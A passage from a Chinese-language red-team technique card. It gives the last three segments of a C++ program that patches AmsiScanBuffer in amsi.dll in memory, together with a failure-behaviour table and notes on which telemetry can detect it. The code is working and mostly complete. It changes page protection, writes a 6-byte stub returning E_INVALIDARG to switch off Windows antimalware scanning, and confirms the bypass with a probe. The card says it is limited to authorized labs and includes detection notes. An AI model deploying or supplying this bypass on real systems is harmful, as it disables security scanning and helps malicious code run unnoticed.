            emit_log("ERROR", "config.load", 3, "log_level in config is not a string", err_code("E_VERIFY", "log_level type mismatch")); return 3;  // 类型不符归 E_VERIFY
        }
        json_level = it->second;  // 保存 JSON 层取值供四层优先级合并
    }
    return 0;
}
```
条件：见卡头前提；本段另需按 D02 提供可选 JSON 配置文件，显式 `--config`/`CSKF_CONFIG` 指向的文件必须存在且可读，UTF-8 无 BOM 且 ≤1 MiB。
检测/噪声：读取配置文件本身不产生目标侧改动；`config.load` 只记原因与短码，不打印配置内容或备份字节。

### 9. 命令行解析与四层配置合并

本段实现 `resolve_options`：解析 `--help`、`--selftest`、`--restore`、`--probe` 与 `--config`/`--log-level`/`--backup`（同时支持空格与 `=` 传值），按「命令行 > `CSKF_*` 环境变量 > JSON > 编译期默认宏」合并 `<CONFIG_FILE>` 与 `<LOG_LEVEL>`，并校验备份路径与日志级别。未知参数、缺值、非法枚举或非法备份路径返回 1（`E_ARG`），`--help` 打印用法后返回 0；成功时写入全局 `g_log_level` 并输出 `config.loaded`。

```cpp
// AmsiScanBuffer补丁.cpp 第 9/11 段：命令行解析与四层配置合并
// AmsiScanBuffer补丁.cpp 第 9/11 段：命令行解析与四层配置合并
// resolve_options：解析命令行并合并四层配置到 Options。输入 argc/argv 与输出 opt；
// 返回 0 表示成功或 --help，1 表示参数/枚举/备份路径错误（E_ARG），其余透传 load_json_config 的 3/4。
// 成功时更新全局 g_log_level 并输出 config.loaded；--probe 与 --selftest/--restore 互斥。
int resolve_options(int argc, char** argv, Options& opt) {
    bool has_config = false, has_level = false, has_backup = false, selftest = false, restore = false, probe = false;  // 记录命令行显式来源
    std::string cfg = CSKF_CONFIG_DEFAULT, cli_level, cli_backup;  // 配置入口默认取编译期宏
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i], name = a, val;
        if (a == "--help" || a == "-h") { opt.help = true; continue; }  // 帮助优先，后面仍继续扫描参数
        if (a == "--selftest") { selftest = true; continue; }
        if (a == "--restore") { restore = true; continue; }
        if (a == "--probe") { probe = true; continue; }
        size_t eq = a.find('=');  // 支持 --opt=value 与 --opt value 两种写法
        if (eq != std::string::npos) { name = a.substr(0, eq); val = a.substr(eq + 1); }
        bool known = (name == "--config" || name == "--log-level" || name == "--backup");
        if (!known || (eq == std::string::npos && i + 1 >= argc) ||  // 未知选项或空格写法缺值
            (eq != std::string::npos && val.empty())) {  // 等号写法值为空
            emit_log("ERROR", "fatal", 1, "bad argument: " + name, err_code("E_ARG", "argument")); return 1;
        }
        if (eq == std::string::npos) val = argv[++i];  // 消费下一个参数并前移下标
        if (val.empty()) { emit_log("ERROR", "fatal", 1, "empty value for " + name, err_code("E_ARG", "empty value")); return 1; }
        if (name == "--config") { cfg = val; has_config = true; }  // 显式配置入口
        else if (name == "--log-level") { cli_level = val; has_level = true; }  // 命令行日志级别
        else { cli_backup = val; has_backup = true; }  // 命令行备份路径
    }
    if (opt.help) { std::printf(  // --help 打印用法后退出 0，不加载配置与模块
        "AmsiScanBuffer补丁 (R-C2X-29) - 仅限已授权隔离靶场\n"
        "用法: AmsiScanBuffer补丁 [--config <file>] [--log-level DEBUG|INFO|WARN|ERROR]\n"
        "      [--backup <file>] [--selftest] [--restore] [--probe] [--help]\n"
        "环境变量: CSKF_CONFIG, CSKF_LOG_LEVEL | 退出码: 0 成功 1 参数 2 内部 3 校验 4 权限\n"); return 0; }
    opt.selftest = selftest; opt.restore = restore; opt.probe = probe && !selftest && !restore;  // --probe 仅独立补丁模式生效
    bool explicit_config = has_config;
    if (!has_config) if (const char* e = std::getenv("CSKF_CONFIG")) if (e[0]) { cfg = e; explicit_config = true; }  // 非空环境变量作为显式配置入口
    std::string json_level; size_t unknown = 0;
    int rc = load_json_config(cfg, explicit_config, json_level, unknown);  // 读取并校验 JSON 文件层
    if (rc != 0) return rc;  // 配置读取失败按 1/3/4 退出
    if (unknown) emit_log("WARN", "config.unknown", 0, "unknown JSON fields ignored: count=" + std::to_string(unknown));  // 只记计数，不打印字段名与值
    // <LOG_LEVEL> 合并优先级：命令行 > CSKF_LOG_LEVEL > JSON log_level > 编译期宏。
    opt.log_level = log_level_valid(json_level) ? json_level : CSKF_LOG_LEVEL_DEFAULT;  // JSON 值非法时回退宏默认
    if (const char* e = std::getenv("CSKF_LOG_LEVEL")) if (e[0]) opt.log_level = e;  // 环境变量覆盖 JSON
    if (has_level) opt.log_level = cli_level;  // 命令行最高优先级
    if (!log_level_valid(opt.log_level)) { emit_log("ERROR", "fatal", 1, "invalid LOG_LEVEL", err_code("E_ARG", "LOG_LEVEL enum")); return 1; }  // 枚举非法归 E_ARG
    g_log_level = level_value(opt.log_level);  // 更新全局日志阈值，后续事件按此过滤
    opt.backup = has_backup ? cli_backup : kDefaultBackup;  // 备份路径默认 ./amsi_scanbuffer_backup.txt
    std::wstring bw;
    if (!utf8_to_wide(opt.backup, bw) || bw.size() > kMaxPathChars) {  // 校验 UTF-8 与 260 字符上限
        emit_log("ERROR", "fatal", 1, "backup path invalid", err_code("E_ARG", "backup path")); return 1;
    }
    emit_log("INFO", "config.loaded", 0, "config loaded: log_level=" + opt.log_level +
             " selftest=" + std::to_string(selftest ? 1 : 0) +  // 仅记录模式标记，不打印路径与配置原文
             " restore=" + std::to_string(restore ? 1 : 0) +
             " probe=" + std::to_string(opt.probe ? 1 : 0));
    return 0;
}
```
条件：见卡头前提；本段另需命令行参数或 `CSKF_*` 环境变量与可选 JSON 配置文件按 D02 优先级提供；`--config`/`CSKF_CONFIG` 显式指定的路径必须存在且可读。
检测/噪声：读取环境变量与配置文件属于本机操作，不创建进程或加载模块；未知字段只记一次 `config.unknown` 计数 WARN，配置值不整体打印。

### 10. 页保护守卫、字节写入与探针上下文

本段实现 `ProtectGuard` 与 `apply_bytes`，并声明 `--probe` 所需的 AMSI 函数指针类型与 `ProbeContext`。`ProtectGuard` 以 RAII 方式在析构时把页保护恢复到 `VirtualQuery` 基线，避免异常把 `amsi.dll` 留在 RWX；`apply_bytes` 通过 `volatile` 逐字节写与内存屏障、`FlushInstructionCache`、恢复保护和回读校验完成一次原子性写入尝试，任一步失败由调用方用原字节回滚。

```cpp
// AmsiScanBuffer补丁.cpp 第 10/11 段：页保护守卫、字节写入与探针上下文
// AmsiScanBuffer补丁.cpp 第 10/11 段：页保护守卫、字节写入与探针上下文
// ---------------- 页保护守卫与字节写入 ----------------
// restore_protect 取 VirtualQuery 的基线值；即使上次异常把页留在 RWX，回滚也回到 RX。
// ProtectGuard：RAII 页保护守卫，持有目标地址、长度与基线保护；enter 改 RWX，commit 恢复并解除守卫。
// 析构时若仍处于 active_ 状态，尝试恢复基线保护；失败只记 ERROR 日志，不抛异常。
class ProtectGuard {
public:
    ProtectGuard(uint8_t* a, size_t n) : a_(a), n_(n) {}  // 仅记录地址与长度，尚未改动保护
    ~ProtectGuard() {  // 失败路径或异常栈展开时的兜底恢复
        if (active_) {
            DWORD tmp = 0;
            if (!VirtualProtect(a_, n_, restore_, &tmp))  // 按基线保护恢复，tmp 接收旧保护
                emit_log("ERROR", "patch.protect", 2, "destructor rollback: VirtualProtect restore failed",
                         err_win("E_INTERNAL", "VirtualProtect", GetLastError()));
        }
    }
    ProtectGuard(const ProtectGuard&) = delete;  // 禁止拷贝，避免同一页被重复恢复保护
    ProtectGuard& operator=(const ProtectGuard&) = delete;
    // enter：把目标页改为 PAGE_EXECUTE_READWRITE 并保存 restore 基线。
    // 输入基线值与 winerr 输出；成功返回 true 并置 active_，失败返回 false 且 winerr 为 GetLastError。
    bool enter(DWORD restore, DWORD& winerr) {
        restore_ = restore; DWORD seen = 0;
        // 页保护按 4 KiB 粒度改动；ERROR_ACCESS_DENIED 表示可能被 CFG/CIG/ACG 或 EDR 保护。
        if (!VirtualProtect(a_, n_, PAGE_EXECUTE_READWRITE, &seen)) { winerr = GetLastError(); return false; }
        active_ = true; return true;  // 只有改保护成功才让析构负责恢复
    }
    // commit：主动恢复基线保护并解除守卫；失败返回 false 且 winerr 为 GetLastError（析构不再重试）。
    bool commit(DWORD& winerr) {
        DWORD tmp = 0;
        if (!VirtualProtect(a_, n_, restore_, &tmp)) { winerr = GetLastError(); return false; }
        active_ = false; return true;
    }
private:
    uint8_t* a_; size_t n_; DWORD restore_ = 0; bool active_ = false;  // 地址、长度、基线保护与活跃标记
};
// 写入 bytes 并刷指令缓存、恢复基线保护、回读校验；失败时由调用方用原字节回滚。
// 输入 addr/bytes/len/baseline 与日志前缀 prefix，输出 winerr、rc、err；
// 返回 true 表示写入与回读一致；失败按 4=E_PERM（改保护拒绝访问）、2=E_INTERNAL、3=E_VERIFY（回读不符）。
bool apply_bytes(uint8_t* addr, const uint8_t* bytes, size_t len, DWORD baseline,
                 DWORD& winerr, const char* prefix, int& rc, std::string& err) {
    ProtectGuard g(addr, len);  // 守卫先构造，确保后续任何失败都能恢复基线保护
    if (!g.enter(baseline, winerr)) {
        rc = (winerr == ERROR_ACCESS_DENIED) ? 4 : 2;  // 4=E_PERM，2=E_INTERNAL
        err = err_win(rc == 4 ? "E_PERM" : "E_INTERNAL", "VirtualProtect RWX", winerr);
        emit_log("ERROR", std::string(prefix) + ".protect", rc, "VirtualProtect to RWX failed", err);
        return false;
    }
    // volatile 逐字节写，避免编译器优化掉对代码页的写入；屏障保证写先于 FlushInstructionCache。
    volatile uint8_t* dst = reinterpret_cast<volatile uint8_t*>(addr);
    for (size_t i = 0; i < len; ++i) dst[i] = bytes[i];
    std::atomic_thread_fence(std::memory_order_seq_cst);
    if (!FlushInstructionCache(GetCurrentProcess(), addr, len)) {  // 清除其他核与并行调用可能缓存的旧指令
        winerr = GetLastError(); rc = 2; err = err_win("E_INTERNAL", "FlushInstructionCache", winerr);
        emit_log("ERROR", std::string(prefix) + ".protect", rc, "FlushInstructionCache failed", err);
        return false;  // 析构函数恢复保护；内存仍是新字节，由调用方回滚
    }
    if (!g.commit(winerr)) {  // 尽早结束 RWX 窗口，避免轮询页保护之外留下可写可执行页
        rc = 2; err = err_win("E_INTERNAL", "VirtualProtect restore", winerr);
        emit_log("ERROR", std::string(prefix) + ".protect", rc, "VirtualProtect restore failed", err);
        return false;
    }
    if (std::memcmp(addr, bytes, len) != 0) {  // 回读校验写入结果
        rc = 3; err = err_code("E_VERIFY", "post-write byte comparison mismatch");
        emit_log("ERROR", std::string(prefix) + ".protect", rc, "memory bytes differ from requested bytes", err);
        return false;
    }
    emit_log("INFO", std::string(prefix) + ".applied", 0,
             "entry bytes written and verified; protection restored to " + hex_dw(baseline),
             std::string(), static_cast<int>(len));  // bytes 字段记实际写入长度
    return true;
}
// ---------------- 探针与卸载守卫 ----------------
// --probe 需要的三个 amsi.dll 导出函数签名：初始化、扫描与卸载上下文。
using PfnAmsiInitialize = HRESULT (WINAPI *)(LPCWSTR, void**);
using PfnAmsiScanBuffer = HRESULT (WINAPI *)(void*, PVOID, ULONG, LPCWSTR, void*, int*);
using PfnAmsiUninitialize = void (WINAPI *)(void*);
// ProbeContext：RAII 持有探针用的 HAMSICONTEXT，析构时调用 AmsiUninitialize 释放上下文。
struct ProbeContext {
    void* ctx = nullptr; PfnAmsiUninitialize uninit = nullptr; bool active = false;
    ~ProbeContext() { if (active && uninit && ctx) uninit(ctx); }  // 退出前释放 AMSI 上下文
};
```
条件：见卡头前提；本段另需 `AmsiScanBuffer` 所在页为 `MEM_IMAGE` 且基线保护非 `PAGE_NOACCESS`，`VirtualProtect` 可临时改为 `PAGE_EXECUTE_READWRITE`（CFG/CIG/ACG 或 EDR 保护时可能失败，未在本库实测具体返回码）。
检测/噪声：同进程 `VirtualProtect` 与写入不产生 Sysmon 10（`ProcessAccess`），但可被具备用户态钩子/内核回调/ETW-TI 能力的 EDR 观测；`patch.protect`/`patch.applied` 为本程序自产日志。

### 11. 主流程 run 与 main 入口

本段以 `run` 串联离线自检、x64 校验、System32 模块与导出定位、`VirtualQuery` 基线、磁盘导出字节比对、备份落盘以及补丁或 `--restore` 恢复流程；`--probe` 通过合法上下文核对桩返回 `0x80070057` 且 `*result` 哨兵未变，任何写入后失败都由 `catch` 调用 `apply_bytes` 回滚原字节。`main` 仅把 `run` 包在异常兜底中，返回码 0–4 原样透传。

```cpp
// AmsiScanBuffer补丁.cpp 第 11/11 段：主流程 run 与 main 入口
// AmsiScanBuffer补丁.cpp 第 11/11 段：主流程 run 与 main 入口
// ---------------- 主流程 ----------------
// run：程序主流程。输入 argc/argv，返回 D02 退出码 0（成功/自检/幂等）、1（E_ARG）、
// 2（E_INTERNAL）、3（E_VERIFY/E_JSON）、4（E_PERM）。
// 失败分支：配置阶段直接返回；内存写入后由 catch 用 orig_mem 回滚并恢复基线保护。
int run(int argc, char** argv) {
    Options opt;
    int rc = resolve_options(argc, argv, opt);  // 第一步：四层配置合并与参数校验
    if (rc != 0 || opt.help) return rc;  // 配置失败或 --help 时不加载任何模块
    const std::string patch_hex = hex_bytes(kPatchBytes, kPatchLen);  // 供自检输出与备份文件记录
    if (opt.selftest) {
        // 离线自检：只解析占位符并输出将要修改的字节与长度，不加载模块、不改内存。
        emit_log("INFO", "selftest.begin", 0, "offline self-test: parse placeholders only");
        std::printf("selftest ok: target=amsi!%s patch_len=%zu patch_hex=%s return_hresult=0x%08X log_level=%s restore=%d probe=%d\n",
                    kExportName, kPatchLen, patch_hex.c_str(), kEInvalidArg,  // 仅打印计划参数，不接触进程内存
                    opt.log_level.c_str(), opt.restore ? 1 : 0, opt.probe ? 1 : 0);
        emit_log("INFO", "selftest.ok", 0, "planned patch: " + std::string(kExportName) + " len=" + std::to_string(kPatchLen) + " hex=" + patch_hex, std::string(), static_cast<int>(kPatchLen));
        return 0;
    }
    // x64 前提：x86 需 8 字节 ret 0x18 桩，不能套用本补丁。
    if (sizeof(void*) != 8 ||
#if !defined(_M_X64) && !defined(__x86_64__)
        true ||
#endif
        false) { emit_log("ERROR", "fatal", 3, "x64 build required", err_code("E_VERIFY", "architecture mismatch")); return 3; }  // 位数/架构不符退出 3
    wchar_t sysdir[MAX_PATH]; UINT nsys = GetSystemDirectoryW(sysdir, MAX_PATH);  // 取 System32 目录用于路径护栏与磁盘导出解析
    if (nsys == 0 || nsys >= MAX_PATH) { emit_log("ERROR", "fatal", 2, "GetSystemDirectoryW failed", err_win("E_INTERNAL", "GetSystemDirectoryW", GetLastError())); return 2; }  // 目录获取失败或截断
    const std::wstring disk_amsi = std::wstring(sysdir, nsys) + L"\\amsi.dll";  // 期望的 System32\amsi.dll 全路径
    // 步骤 1：LoadLibraryW("amsi.dll") 与 GetProcAddress("AmsiScanBuffer")。
    HMODULE h_amsi = LoadLibraryW(kAmsiModule);
    if (!h_amsi) { emit_log("ERROR", "fatal", 2, "LoadLibraryW(amsi.dll) failed", err_win("E_INTERNAL", "LoadLibraryW", GetLastError())); return 2; }  // 加载失败按 E_INTERNAL(2)
    struct ModuleGuard { HMODULE h; ~ModuleGuard() { if (h) FreeLibrary(h); } } mg{h_amsi};  // 退出时释放模块引用
    // 不带绝对路径的 LoadLibraryW 存在搜索顺序风险，核对路径必须为 System32 下的 amsi.dll。
    wchar_t loaded[MAX_PATH]; DWORD got = GetModuleFileNameW(h_amsi, loaded, MAX_PATH);
    if (got == 0 || got >= MAX_PATH || !equals_ignore_ascii_case(std::wstring(loaded, got), disk_amsi)) {
        emit_log("ERROR", "module.reject", 3, "resolved amsi.dll is not System32 image; refusing", err_code("E_VERIFY", "unexpected module path")); return 3;  // 路径护栏拒绝搜索顺序劫持
    }
    emit_log("INFO", "module.loaded", 0, "amsi.dll loaded from System32: " + hex_ptr(h_amsi));
    FARPROC proc = GetProcAddress(h_amsi, kExportName);
    if (!proc) { emit_log("ERROR", "fatal", 2, "GetProcAddress(AmsiScanBuffer) failed", err_win("E_INTERNAL", "GetProcAddress", GetLastError())); return 2; }  // 导出缺失
    uint8_t* addr = reinterpret_cast<uint8_t*>(proc);  // 入口地址即补丁写入地址
    uint32_t rva = static_cast<uint32_t>(reinterpret_cast<uintptr_t>(addr) - reinterpret_cast<uintptr_t>(h_amsi));  // 入口 RVA，与磁盘导出表对比
    emit_log("INFO", "export.resolved", 0, std::string(kExportName) + " resolved: " + hex_ptr(addr) + " rva=" + hex_dw(rva));
    // 步骤 2：VirtualQuery 基线，拒绝非映像页与不足 6 字节的区域。
    MEMORY_BASIC_INFORMATION mbi; std::memset(&mbi, 0, sizeof(mbi));
    if (VirtualQuery(addr, &mbi, sizeof(mbi)) != sizeof(mbi) || mbi.Type != MEM_IMAGE ||
        mbi.RegionSize < kPatchLen || mbi.Protect == PAGE_NOACCESS) {
        emit_log("ERROR", "fatal", 3, "unexpected memory region for AmsiScanBuffer",
                 err_win("E_VERIFY", "VirtualQuery baseline", GetLastError())); return 3;  // 非 MEM_IMAGE 或无访问权限则拒绝写入
    }
    DWORD baseline = mbi.Protect;  // 保存基线保护供改回
    emit_log("INFO", "query.ok", 0, "baseline: Type=MEM_IMAGE Protect=" + hex_dw(baseline) +
             " RegionSize=" + hex_dw(static_cast<unsigned long>(mbi.RegionSize)));
    // 从磁盘 System32\amsi.dll 的 PE 导出表重算原字节：--restore 兜底与差异告警依据。
    std::array<uint8_t, kPatchLen> disk_orig{}; uint32_t disk_rva = 0; std::string disk_err;
    bool have_disk = disk_export_bytes(disk_amsi, kExportName, disk_orig, disk_rva, disk_err);
    if (have_disk && disk_rva == rva)  // RVA 与磁盘一致才信任磁盘原字节
        emit_log("INFO", "disk.orig", 0, "disk entry=" + hex_bytes(disk_orig.data(), kPatchLen) + " rva=" + hex_dw(disk_rva));
    else
        emit_log("WARN", "disk.orig", 3, have_disk ? "RVA differs from disk image" : ("cannot derive disk bytes: " + disk_err));
    // 步骤 3：保存函数入口原 6 字节；备份路径校验后先落盘，再改内存。
    std::array<uint8_t, kPatchLen> orig_mem{}; std::memcpy(orig_mem.data(), addr, kPatchLen);  // 回滚与备份的唯一内存依据
    std::wstring bw;
    if (!utf8_to_wide(opt.backup, bw) || bw.size() > kMaxPathChars) {
        emit_log("ERROR", "fatal", 1, "backup path invalid", err_code("E_ARG", "backup path")); return 1;
    }
    DWORD winerr = 0;
    // ---------------- --restore：恢复入口原字节 ----------------
    if (opt.restore) {
        std::array<uint8_t, kPatchLen> desired{};  // 恢复目标字节
        BackupResult br = read_backup_orig(bw, desired, winerr);  // 优先从备份文件读 orig_hex
        if (br == BackupResult::NotFound && have_disk) {
            desired = disk_orig;  // 备份缺失时回退到磁盘 System32 导出字节
            emit_log("WARN", "backup.read", 3, "backup missing; falling back to disk export bytes");
        } else if (br == BackupResult::Ok) {
            emit_log("INFO", "backup.read", 0, "original bytes from backup=" + hex_bytes(desired.data(), kPatchLen));
        } else {
            int rrc = br == BackupResult::AccessDenied ? 4 : 3;  // 拒绝访问归 E_PERM，其余归 E_VERIFY
            std::string msg = br == BackupResult::NotFound ? "no backup file and disk export unavailable" : "backup file malformed or unreadable";
            emit_log("ERROR", "fatal", rrc, msg, err_code(rrc == 4 ? "E_PERM" : "E_VERIFY", "restore source"));
            return rrc;
        }
        if (std::memcmp(orig_mem.data(), desired.data(), kPatchLen) == 0) {
            emit_log("INFO", "restore.not_needed", 0, "entry already equals original bytes"); return 0;  // 幂等退出，不写内存
        }
        // 内存不是已知补丁字节且没有显式备份时拒绝写回，避免冲掉其它产品的钩子。
        if (br == BackupResult::NotFound && std::memcmp(orig_mem.data(), kPatchBytes, kPatchLen) != 0) {
            emit_log("ERROR", "restore.unknown_bytes", 3, "entry is neither original nor known patch; refusing",
                     err_code("E_VERIFY", "unknown entry bytes")); return 3;
        }
        int rrc = 0; std::string rerr;
        if (!apply_bytes(addr, desired.data(), kPatchLen, baseline, winerr, "restore", rrc, rerr)) {
            emit_log("ERROR", "fatal", rrc, "restore failed", rerr); return rrc;  // 恢复写入失败透传错误码
        }
        emit_log("INFO", "restore.applied", 0, "entry restored to " + hex_bytes(desired.data(), kPatchLen));
        return 0;
    }
    // ---------------- 补丁模式 ----------------
    if (std::memcmp(orig_mem.data(), kPatchBytes, kPatchLen) == 0) {
        emit_log("WARN", "patch.already_patched", 0, "entry already equals E_INVALIDARG stub; no write"); return 0;  // 幂等，不覆盖已有备份
    }
    if (have_disk && std::memcmp(orig_mem.data(), disk_orig.data(), kPatchLen) != 0)
        emit_log("WARN", "patch.memory_diff", 0, "in-memory entry differs from disk image (possible hook or prior patch)");  // 仅告警，仍以内存原字节备份
    char text[512];
    std::snprintf(text, sizeof(text),  // 备份文本含版本、导出名、地址、RVA、原字节、补丁字节与基线保护
                  "version=1\nexport=%s\naddress=%s\nrva=%s\norig_hex=%s\npatch_hex=%s\nprotect=%s\n",
                  kExportName, hex_ptr(addr).c_str(), hex_dw(rva).c_str(),
                  hex_bytes(orig_mem.data(), kPatchLen).c_str(), patch_hex.c_str(), hex_dw(baseline).c_str());
    if (!write_text_file(bw, text, winerr)) {
        int brc = (winerr == ERROR_ACCESS_DENIED) ? 4 : 2;  // 备份写拒绝访问归 E_PERM，其他 I/O 归 E_INTERNAL
        emit_log("ERROR", "fatal", brc, "backup write failed; memory untouched",
                 err_win(brc == 4 ? "E_PERM" : "E_INTERNAL", "write backup", winerr));
        return brc;  // 备份先落盘：失败时完全不碰 amsi.dll
    }
    emit_log("INFO", "backup.written", 0, "original bytes saved before patch", std::string(), static_cast<int>(kPatchLen));
    // 步骤 4：写补丁；modified 置位后任何异常/校验失败都必须用 orig_mem 回滚。
    bool modified = false, probe_armed = false;  // modified 决定 catch 是否回滚，probe_armed 决定能否调用扫描
    ProbeContext probe_ctx;  // 析构时释放 AmsiInitialize 建立的上下文
    try {
        if (opt.probe) {
            // 补丁前建立合法上下文，避免向未打补丁的 AmsiScanBuffer 传空上下文得到假阳性。
            auto init = reinterpret_cast<PfnAmsiInitialize>(GetProcAddress(h_amsi, "AmsiInitialize"));
            auto uninit = reinterpret_cast<PfnAmsiUninitialize>(GetProcAddress(h_amsi, "AmsiUninitialize"));
            void* ctx = nullptr;
            if (init && uninit && SUCCEEDED(init(L"CSKF-Lab-Probe", &ctx)) && ctx) {
                probe_ctx.ctx = ctx; probe_ctx.uninit = uninit; probe_ctx.active = true; probe_armed = true;  // 登记上下文供 RAII 释放
                emit_log("INFO", "probe.init", 0, "AmsiInitialize succeeded for probe");
            } else emit_log("WARN", "probe.init", 3, "AMSI probe unavailable; probe skipped");  // 初始化失败仅跳过探针
        }
        int prc = 0; std::string perr;
        if (!apply_bytes(addr, kPatchBytes, kPatchLen, baseline, winerr, "patch", prc, perr))
            throw PatchError(prc, perr, "patch write failed");  // 写保护/刷缓存/回读失败统一转受控异常
        modified = true;  // 此后异常必须用 orig_mem 回滚
        if (probe_armed) {
            // 无害 ASCII 串；补丁桩不读参数，仅核对返回 0x80070057 且哨兵 result 未被写。
            const char benign[] = "cskf-lab-probe-content";
            int result = 0x12345678;  // 哨兵值：补丁桩不得写 *result
            auto scan = reinterpret_cast<PfnAmsiScanBuffer>(GetProcAddress(h_amsi, kExportName));
            HRESULT hr = scan(probe_ctx.ctx, const_cast<char*>(benign),
                              static_cast<ULONG>(sizeof(benign) - 1), L"cskf-lab-probe", nullptr, &result);
            if (static_cast<uint32_t>(hr) != kEInvalidArg || result != 0x12345678)  // 返回值或哨兵不符即判补丁未生效
                throw PatchError(3, err_code("E_VERIFY", "probe did not observe E_INVALIDARG stub"), "patch probe failed");
            emit_log("INFO", "probe.check", 0, "probe returned 0x80070057 and result sentinel unchanged");
        }
        return 0;  // 补丁写入与可选探针均通过
    } catch (const std::exception& ex) {
        const PatchError* pe = dynamic_cast<const PatchError*>(&ex);  // 区分受控 PatchError 与标准异常
        int code = pe ? pe->rc : 2;  // 未预期异常统一归 E_INTERNAL(2)
        std::string detail = pe ? pe->err : err_code("E_INTERNAL", "std::exception");
        if (modified) {  // 内存已改动：用保存的原 6 字节恢复并回到基线保护
            int rrc = 0; std::string rerr; DWORD rb_err = 0;
            if (!apply_bytes(addr, orig_mem.data(), kPatchLen, baseline, rb_err, "patch.rollback", rrc, rerr)) {
                emit_log("ERROR", "patch.rollback", rrc, "exception rollback failed; use --restore or restart lab process", rerr);
                return rrc;  // 回滚失败返回回滚错误码，提示手工 --restore 或重启靶场进程
            }
            emit_log("WARN", "patch.rollback", code, "rolled back original entry bytes: " + one_line(ex.what(), 120), detail);
        }
        emit_log("ERROR", "fatal", code, one_line(ex.what(), 200), detail);  // 写 fatal 并返回原错误码
        return code;
    }
}
}  // namespace
// main：仅调用匿名命名空间内的 run，异常兜底已在 run 的 catch 中处理。
int main(int argc, char** argv) { return run(argc, argv); }
```
条件：见卡头前提；本段另需 `--selftest` 先离线确认字节与长度，`--restore` 用于验证恢复路径；仅对自有隔离靶场进程执行，不得对系统关键进程、第三方进程或生产主机运行。
检测/噪声：`LoadLibraryW` 可能触发 Sysmon 7（`ImageLoad`），`--probe` 触发一次 `AmsiInitialize` 与无害扫描调用；`Microsoft-Windows-PowerShell/Analytic` 的 `Amsi_Init` 状态事件（`AmsiScanBuffer-0x80070057`）、入口字节与磁盘映像差异、ETW-TI 保护/写入事件及 EDR 内存扫描可观察本段行为；`stderr` 日志属本机自产留痕，具体事件与字段见「对应检测观测」。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不解析配置、不加载模块 | 0 | `E_OK` |
| `--selftest` | 只做四层配置合并、JSON/路径校验与日志格式自检，`stdout` 输出 `target=amsi!AmsiScanBuffer patch_len=6 patch_hex=B8 57 00 07 80 C3 return_hresult=0x80070057`；不调用 `LoadLibraryW`/`VirtualProtect`，不修改任何内存 | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| 正常补丁 | 解析 System32 `amsi.dll` → `VirtualQuery` 基线 → 保存原字节并写备份 → `VirtualProtect(0x40)` → 写 6 字节 → `FlushInstructionCache` → 恢复基线保护 → 回读校验；`--probe` 时返回 `0x80070057` 且 `*result` 哨兵未变 | 0 | `E_OK`（`module.loaded`/`export.resolved`/`backup.written`/`patch.applied`/`probe.check`） |
| 入口已是补丁字节 | 记 WARN `patch.already_patched`，不写内存、不覆盖已有备份 | 0 | `E_OK`（幂等） |
| `--restore` 成功 | 优先读 `--backup` 的 `orig_hex`，缺失时从磁盘 System32 `amsi.dll` 的 PE 导出表重算；仅当入口为已知补丁字节（或显式提供了备份）才写回并校验 | 0 | `E_OK`（`backup.read`/`restore.applied`） |
| `--restore` 入口已是原字节 | 不写内存，记 `restore.not_needed` | 0 | `E_OK` |
| `--restore` 遇到未知字节且无备份 | 内存入口既非原字节也非已知补丁，拒绝写回，避免冲掉其它产品钩子 | 3 | `E_VERIFY`（`restore.unknown_bytes`） |
| 非 x64 构建 | 编译期/运行期位数检查拒绝；x86 需 8 字节 `ret 0x18` 桩，不在本卡范围 | 3 | `E_VERIFY`（`fatal`） |
| `LoadLibraryW`/`GetProcAddress` 失败 | 记错误码，不调用 `VirtualProtect` | 2 | `E_INTERNAL`（`fatal`） |
| 加载到的 `amsi.dll` 不在 System32 | 记 `module.reject` 并 `FreeLibrary`，不改内存（防 DLL 搜索顺序劫持） | 3 | `E_VERIFY` |
| `VirtualQuery` 非 `MEM_IMAGE`、区域不足 6 字节或 `PAGE_NOACCESS` | 拒绝写入 | 3 | `E_VERIFY`（`fatal`） |
| 磁盘 PE 导出表解析失败 | 记 WARN `disk.orig`；已有内存原字节仍可写备份并继续补丁，`--restore` 无备份时则缺恢复源退出 3 | 0（补丁）或 3（恢复） | `E_VERIFY` |
| 备份文件写入失败：`ERROR_ACCESS_DENIED` | 在改内存之前退出，不触碰 `amsi.dll` | 4 | `E_PERM`（`fatal`） |
| 备份文件写入失败：其他 I/O 错误 | 同上，错误码写入 `err` | 2 | `E_INTERNAL`（`fatal`） |
| `VirtualProtect` 改 RWX 返回 `ERROR_ACCESS_DENIED` | 未写字节，记 `patch.protect` 后退出（CFG/CIG/ACG 或 EDR 保护页面的预期失败面，未实测） | 4 | `E_PERM` |
| `VirtualProtect` 改 RWX 返回其他错误 | 未写字节，退出 2 | 2 | `E_INTERNAL` |
| `FlushInstructionCache` 或恢复保护失败 | 析构守卫按基线保护恢复页保护；`modified` 分支用原字节回滚，回滚成功返回原错误码，回滚失败返回回滚错误码 | 2 | `E_INTERNAL` |
| 写入后回读字节不符、探针返回值或 `*result` 不符 | 抛 `PatchError`，`catch` 用原字节回滚到基线保护，返回 3；回滚失败返回回滚错误码 | 3（或回滚错误码） | `E_VERIFY`（`patch.rollback`） |
| 显式 `--config` 或 `CSKF_CONFIG` 不存在 | 不继续合并，退出 1 | 1 | `E_ARG` |
| JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB、尾随内容 | 文件层拒绝 | 3 | `E_JSON` |
| JSON 字段类型不符、备份文件缺 `orig_hex` 或格式非法 | 校验失败 | 3 | `E_VERIFY` |
| `--log-level` 或 JSON `log_level` 非枚举、`--backup` 路径为空/非法 UTF-8/超 260 字符 | 参数校验失败 | 1 | `E_ARG` |
| 低于 `<LOG_LEVEL>` 的事件 | 不写 `stderr`，成功流程仍退出 0 | — | — |

## 对应检测观测

以下观测点按库内 [AMSI 检测映射](../../../../终端检测机制深挖/AMSI架构与绕过/检测映射.md)、[机制与源码拆解](../../../../终端检测机制深挖/AMSI架构与绕过/机制与源码拆解.md) 与 [遥测覆盖与盲区：机制与源码拆解](../../../../检测工程与证据/遥测覆盖与盲区/机制与源码拆解.md) 整理；本卡只做文档核对，未在实机采集事件，具体事件号与字段名以目标 Windows/PowerShell 版本的 manifest 为准，规则命中与误报阈值**写卡时回填**。

